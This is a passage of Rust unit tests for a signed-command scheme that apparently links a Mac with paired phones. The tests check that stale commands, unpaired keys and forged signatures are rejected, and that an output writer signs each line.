        assert_eq!(verify_command(&old, now + 30 + COMMAND_FRESH_MS + 1, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "stale");
        // a key the Mac never paired, and one that claims the phone's key
        let stranger = id();
        let e = sign_command(&stranger, "", &cmd, now + 40).unwrap();
        assert_eq!(verify_command(&e, now + 41, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "not a phone this Mac paired");
        let mut forged = e.clone();
        forged["pk"] = json!(pk_of(&phone));
        assert_eq!(verify_command(&forged, now + 41, &mut last, |pk, p| phones.admit(pk, p)).unwrap_err(), "bad signature");
    }

    #[test]
    fn signed_lines_writer_signs_each_line() {
        let phone = id();
        let ch = tls::random_key();
        let mut out = SignedLines::new(Vec::new(), Signer::new(&phone, "", &ch, "k").unwrap());
        write!(out, "one\ntw").unwrap();
        writeln!(out, "o").unwrap();
        let lines: Vec<Value> = String::from_utf8(out.inner.clone()).unwrap().lines().map(|l| serde_json::from_str(l).unwrap()).collect();
        assert_eq!(lines.iter().map(|l| l["body"].as_str().unwrap()).collect::<Vec<_>>(), ["one", "two"]);
        let mut v = Verifier { pk: pk_of(&phone), challenge: ch, key: "k".into(), last: 0 };
        v.verify(&lines[0], 0).unwrap();
        assert_eq!(v.next(&lines[1]).unwrap(), "two");
    }
}
